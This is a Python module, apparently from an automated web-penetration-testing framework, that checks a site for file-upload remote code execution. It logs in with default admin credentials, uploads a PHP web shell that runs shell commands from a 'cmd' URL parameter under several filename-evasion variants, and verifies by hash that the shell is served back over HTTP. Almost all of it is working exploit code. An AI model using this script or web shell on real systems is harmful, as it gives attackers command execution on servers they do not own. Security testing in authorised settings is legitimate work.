"""File Upload RCE: prueba multiples evasiones de extension y confirma
que el archivo subido se recupera identico (hash) via HTTP.

El archivo puede servirse por /static/uploads/<f> (Flask static) o por
/download/<f> (endpoint del CMS/Kirby). Se prueban ambos y se confirma
con sha256 que es exactamente el binario que subimos (descarta shells
viejas de runs anteriores)."""
import hashlib
import io
import re
import time

KEY = "rce"
SHARED_SESSION = True   # requiere login admin

_LINK_RX = re.compile(
    r"(?:/static/uploads/|/download/)[^\s\"'<>]+", re.IGNORECASE)


def _find_links(text: str):
    return _LINK_RX.findall(text or "")


def _try_upload(attacker, url, fname, payload_bytes, sha):
    files = {"file": (fname, io.BytesIO(payload_bytes), "application/x-php")}
    r = attacker._post(url, files=files)
    if r is None or r.status_code not in (200, 302):
        return None

    links = _find_links(r.text)
    # El POST suele redirigir a /admin/files: buscar ahi tambien.
    for extra in (f"{attacker.base_url}/admin/files",
                  f"{attacker.base_url}/admin/upload",
                  f"{attacker.base_url}/admin"):
        page = attacker._get(extra)
        if page is not None:
            links += _find_links(page.text)

    seen = set()
    for hint in links:
        if hint in seen:
            continue
        seen.add(hint)
        test = hint if hint.startswith("http") else f"{attacker.base_url}{hint}"
        v = attacker._get(test)
        if v is not None and v.status_code == 200:
            if hashlib.sha256(v.content).hexdigest()[:16] == sha:
                return test
    return None


def run(attacker):
    attacker._start_clock()
    if not attacker._login_as("admin", "admin123"):
        return attacker._fail(KEY, f"{attacker.base_url}/admin/upload",
                              payload="shell.php",
                              description="No se pudo autenticar como admin.")

    url = f"{attacker.base_url}/admin/upload"
    base = f"CYBERSEC-{int(time.time()*1000)}"
    fnames = attacker.payloads(KEY) or ["shell.php"]

    for i, fname in enumerate(fnames):
        marker = f"{base}-{i}"
        shell = (
            "<?php /* " + marker + " */ "
            "if(isset($_GET['cmd'])){ echo '<pre>';"
            " system($_GET['cmd']); echo '</pre>'; } ?>"
        ).encode()
        sha = hashlib.sha256(shell).hexdigest()[:16]
        served = _try_upload(attacker, url, fname, shell, sha)
        if served:
            return attacker._ok(
                KEY, url,
                payload=f"{fname} (sha256={sha})",
                snippet=f"Shell subida y recuperable identica: {served}",
                description="Sin whitelist de extension; archivo ejecutable "
                            "recuperable byte-a-byte via HTTP.",
                evidence={"served_url": served, "marker": marker,
                          "filename": fname,
                          "verified_byte_for_byte": True},
            )

    return attacker._fail(KEY, url, payload=fnames[0],
                          description="Ninguna variante fue servible "
                                      "(whitelist efectiva).")
